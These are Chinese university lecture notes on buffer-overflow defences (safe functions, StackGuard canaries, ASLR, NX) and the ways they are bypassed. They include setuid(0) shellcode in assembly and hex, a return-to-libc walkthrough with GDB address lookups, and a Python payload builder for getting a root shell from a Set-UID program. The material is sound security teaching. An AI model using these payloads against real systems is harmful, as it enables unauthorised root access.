# 第10讲 缓冲区溢出攻击的防御措施及破解

**课程信息**
*   **课程**：网络安全 (COMP6216P)
*   **单位**：中国科学技术大学
*   **讲师**：曾凡平 (billzeng@ustc.edu.cn)

---

## 9A.1 防御措施概述

缓冲区溢出问题由来已久，目前已被广泛采用的防御措施如下：

### (1) 更安全的函数
*   **问题**：部分内存复制函数（如 `strcpy`, `sprintf`, `strcat`, `gets`）靠特殊字符判断结束，复制长度取决于数据，易被控制。
*   **对策**：使用由开发者在代码中指定长度的函数。
*   **替代方案**：
    *   `strcpy()` $\rightarrow$ `strncpy()`
    *   `sprintf()` $\rightarrow$ `snprintf()`
    *   `strcat()` $\rightarrow$ `strncat()`
    *   `gets()` $\rightarrow$ `fgets()`
*   **注意**：安全函数只是相对安全。若指定长度超过缓冲区实际大小，仍存在溢出问题。

### (2) 更安全的动态链接库
*   **原理**：在不修改二进制程序的情况下，通过动态链接更安全的库函数来提升安全性。
*   **示例**：
    *   **libsafe** (BellLabs)：为问题函数提供安全版本，基于 `ebp` 进行边界检测，不允许复制超出帧指针边界。
    *   **libmib** (C++)：为 `strcpy()` 等函数提供安全版本。

### (3) 程序静态分析
*   **目的**：不消除溢出，而是警告开发者代码中潜在的不安全模式。
*   **工具**：一般集成在命令行或编辑器中（如 Cigital 开发的 `ITS4`），帮助在开发早期识别 C/C++ 危险代码。

### (4) 编程语言
*   **原理**：使用本身具备自动边界检查的语言。
*   **示例**：Java, Python。

### (5) 编译器
编译器可控制栈布局并插入完整性验证指令。
*   **Stackshield**：将返回地址备份到安全区域，函数返回时对比栈中地址与备份是否一致。
*   **StackGuard**：在返回地址与缓冲区之间设置“哨兵”（Canary）。
    *   溢出发生时，Canary 会先被修改。
    *   函数返回时检查 Canary 是否与原始值相同。

### (6) 操作系统
*   **地址空间布局随机化 (ASLR)**：
    *   通过操作系统加载程序随机化进程内存布局。
    *   增加攻击者猜测 Shellcode 正确地址的难度。
    *   **破解**：增加攻击串长度，通过多次暴力攻击。

### (7) 硬件体系结构
*   **NX bit (No-Execute)**：
    *   将代码与数据分离，把栈等数据区域标记为不可执行。
    *   CPU 拒绝执行这些区域的代码。
    *   **破解**：return-to-libc 攻击。

---

## 9A.2 Bash 和 Dash 的保护机制

### 保护机制原理
*   当 Shellcode 试图执行 `/bin/sh` 攻击 Set-UID (root特权) 程序时：
*   **现象**：即使攻击成功，获得的 Shell 仍是普通用户权限。
*   **原因**：Ubuntu 16.06 及后续版本的 Dash/Bash 发现有效用户 ID (euid) 与真实用户 ID (ruid) 不一致时，会主动放弃特权（将 euid 变为 ruid）。 Let `/bin/sh` 指向 `/bin/dash`。

### 演示与验证
```bash
$ sudo sysctl -w kernel.randomize_va_space=0  # 关闭ASLR
$ ls -l lvictim
-rwsrwsr-x 1 root i ... lvictim  # Set-UID 程序
$ ./lvictim
$ id
uid=1000(i) ...  # 未获得 root 权限
$ cat /etc/shadow
Permission denied
```

### 破解方法
在执行 `/bin/sh` 之前，强制使 `uid = euid = 0`，从而保住特权。
*   **方法**：调用 `setuid(0)`。

#### C 语言实现 setuid(0)
```c
// setuid0shell.c
void do_setuid0shell(int n) {
    setuid(n);
    char * name[2];
    name[0] = "/bin/sh";
    name[1] = NULL;
    execve(name[0], name, NULL);
}
```

#### 汇编实现 setuid(0)
```c
void doasm_setuid0() {
    __asm__(
        "xor %ebx,%ebx ;"
        "xor %eax,%eax ;"
        "movb $0xd5,%al ;"  // 0xd5 对应 setuid 系统调用
        "int $0x80;"        // 系统中断
    );
}
```

#### 提取 Shellcode
通过 `objdump -d` 提取操作码：
```c
char setuid0[]=
    "\x31\xdb"      // xor %ebx,%ebx
    "\x31\xc0"      // xor %eax,%eax
    "\xb0\xd5"      // mov $0xd5,%al
    "\xcd\x80";     // int $0x80
```

### 攻击实施
1.  拼接 `setuid(0)` 的 Shellcode 和执行 `/bin/sh` 的 Shellcode。
2.  将其作为新的 Payload 攻击特权程序。
3.  结果：获得 root 权限 (`uid=0(root)`).

---

## 9A.3 地址随机化 (ASLR)

### 基本原理
*   **栈地址非固定**：栈中数据的地址基于帧指针 `ebp` 和栈指针 `esp` 计算，而非固定地址。
*   只要 `ebp` 和 `esp` 正确设置，栈在内存中的具体位置不影响程序访问数据。
*   **ASLR 实现**：Linux 中由 ELF 加载器在程序加载阶段实现。

### Linux 配置 (kernel.randomize\_va\_space)
用户可通过内核变量控制 ASLR 类型：
*   **0**：关闭地址随机化。
*   **1**：栈地址随机化。
*   **2**：栈和堆地址随机化 (系统默认)。

### ASLR 的有效性与局限
*   **熵 (Entropy)**：衡量随机程度。
    *   32位 Linux 静态 ASLR 下：栈的可用熵为 **19bit**，堆为 **13bit**。
*   **暴力破解**：
    *   栈基地址只有 $2^{19} = 524288$ 种可能性。
    *   在 32 位系统中，可通过编写脚本重复攻击（do_attack.sh）来暴力猜解。
*   **防御暴力破解**：部分实现（如 grsecurity）在程序频繁崩溃后会暂停该程序的执行。

---

## 9A.4 栈不可执行 (NX) 及 return-to-libc 攻击

### 栈不可执行 (NX/DEP)
*   **原理**：硬件层面标记内存区域为“不可执行”。GCC 编译时默认启用。
*   **演示**：
    *   使用 `execstack -s bufferNX` 设置栈可执行 $\rightarrow$ 攻击成功。
    *   使用 `execstack -c bufferNX` 设置栈不可执行 $\rightarrow$ `Segmentation fault`。

### 绕过 NX：return-to-libc 攻击
*   **思路**：不需在栈中执行代码，而是跳转到内存中已存在的共享库（如 `libc`）代码。
*   **核心目标**：调用 `libc` 中的 `system()` 函数。
*   **利用**：使 `system()` 执行参数 `"/bin/sh"`。

### 攻击原理示意
1.  **system() 函数地址**：覆盖返回地址。
2.  **exit() 函数地址**：紧随 `system()` 地址之后，作为 `system` 函数执行完后的返回地址（可选，为了优雅退出）。
3.  **"/bin/sh" 字符串地址**：作为 `system()` 的参数，放在栈中。

**栈布局（从低地址到高地址）**：
1.  `buffer` (填充数据)
2.  `system()` 的地址 (覆盖原函数返回地址)
3.  `exit()` 的地址 (模拟 `system` 的返回地址)
4.  `"/bin/sh"` 的地址 (作为 `system` 的参数)

### 攻击步骤

#### 任务 A: 找到 system() 地址
关闭 ASLR 后，libc 加载地址固定。使用 GDB 调试：
```bash
$ sudo sysctl -w kernel.randomize_va_space=0
$ gdb ./stack
(gdb) b main
(gdb) r
(gdb) print system
$1 = {<text variable...>} 0xb7e43da0 <__libc_system>
(gdb) print exit
$2 = ... 0xb7e379d0 <__GI_exit>
```

#### 任务 B: 找到 "/bin/sh" 字符串地址
*   **方法**：利用环境变量。定义 `MYSHELL="/bin/sh"`，并 export。
*   **获取地址代码 (envaddr.c)**：
    ```c
    char *shell = (char *)getenv("MYSHELL");
    printf("Address: %x\n", (unsigned int)shell);
    ```
*   **注意**：程序名称长度影响环境变量地址。需确保获取地址的程序名与漏洞程序名长度一致（或路径一致）。

#### 任务 C: 确定参数在栈中的位置
*   `system()` 原型：`int system(const char *command)`。
*   **函数调用约定**：
    *   `call` 指令会将返回地址 push 到栈顶。
    *   被调用函数的参数位于栈中 `esp + 4` (即返回地址之上)。
    *   因此，`system()` 入口处的 `esp` 指向返回地址 (`exit()` 的地址)，`esp + 4` 指向参数 (`"/bin/sh"` 的地址)。

#### 验证偏移量
通过 GDB 调试确定 buffer 起始地址到 `system` 函数所需参数位置的偏移。
*   示例中计算出偏移为 **112** 字节处放置 `system` 地址。
*   `system` 地址 (4字节) + `exit` 地址 (4字节) + 参数地址。
*   总偏移验证：`116 + 4 = 120` 处存放参数地址。

#### 构造 Payload (Python 示例)
```python
# libc_exploit.py 核心逻辑
a3 = 0xbffffe16    # "/bin/sh" 地址
content[120:124] = (a3).to_bytes(4, byteorder='little')

a2 = 0xb7e379d0    # exit() 地址
content[116:120] = (a2).to_bytes(4, byteorder='little')

a1 = 0xb7e43da0    # system() 地址 (覆盖原返回地址)
content[112:116] = (a1).to_bytes(4, byteorder='little')
```

### 返回导向编程 (ROP)
*   **发展**：Shacham (2007) 提出 ROP，推广了 return-to-libc。
*   **思想**：不一定要返回到整个函数，而是利用内存中以 `ret` 结尾的小指令序列（Gadgets）。
*   **能力**：图灵完备，可利用 libc 中的片段组合出任意操作。

---

## 9A.5 StackGuard 及其在 gcc 中的实现

### 基本原理
*   **思想**：在函数返回前检测返回地址是否被修改。
*   **机制**：在返回地址和缓冲区之间插入一个 **哨兵 (Canary)**。
    *   攻击若要覆盖返回地址，必须先覆盖 Canary。
    *   函数返回时检查栈中 Canary 是否与备份值一致。

### GCC 实现
*   **启用**：GCC 默认启用。
*   **禁用**：编译参数 `-fno-stack-protector`。
*   **汇编分析**：
    1.  **序言 (Setup)**：从 `%gs:0x14` 取出随机秘密值，放入栈中（通常在 `ebp` 附近）。
    2.  **执行**：函数体运行。
    3.  **后记 (Check)**：
        *   从栈中取出 Canary。
        *   与 `%gs:0x14` 中的原值进行 `xor` 比较。
        *   若不相等 (结果非0)，跳转到 `__stack_chk_fail` 报错终止。

### 运行效果
若发生溢出，程序中止并报错：
```
*** stack smashing detected ***: ./stackguard terminated
Aborted (core dumped)
```

### 破解方法
*   利用 **格式化字符串漏洞 (Format String Vulnerability)** 可读取或修改内存，从而绕过或泄漏 Canary（将在后续课程讲解）。